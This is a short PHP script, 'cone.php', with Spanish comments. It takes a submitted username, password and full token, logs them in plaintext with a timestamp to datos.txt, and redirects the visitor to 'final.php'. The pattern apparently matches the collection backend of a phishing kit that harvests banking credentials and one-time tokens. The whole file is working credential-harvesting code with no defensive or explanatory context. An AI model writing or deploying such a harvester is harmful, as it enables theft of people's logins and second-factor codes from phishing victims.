<?php
// cone.php - Recibe y guarda los datos
session_start();

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $usuario = isset($_POST['usr']) ? $_POST['usr'] : (isset($_SESSION['usuario']) ? $_SESSION['usuario'] : '');
    $clave = isset($_POST['pwd']) ? $_POST['pwd'] : (isset($_SESSION['clave']) ? $_SESSION['clave'] : '');
    $token = isset($_POST['token_completo']) ? $_POST['token_completo'] : '';

    // Si tenemos datos, los guardamos en un archivo de texto (datos.txt)
    if (!empty($usuario) || !empty($token)) {
        $registro = "Fecha: " . date("Y-m-d H:i:s") . " | Usuario: " . $usuario . " | Clave: " . $clave . " | Token: " . $token . "\n";
        file_put_contents("datos.txt", $registro, FILE_APPEND);
    }

    // Redirigir a la pantalla final o la que corresponda
    header("Location: final.php");
    exit();
}
?>
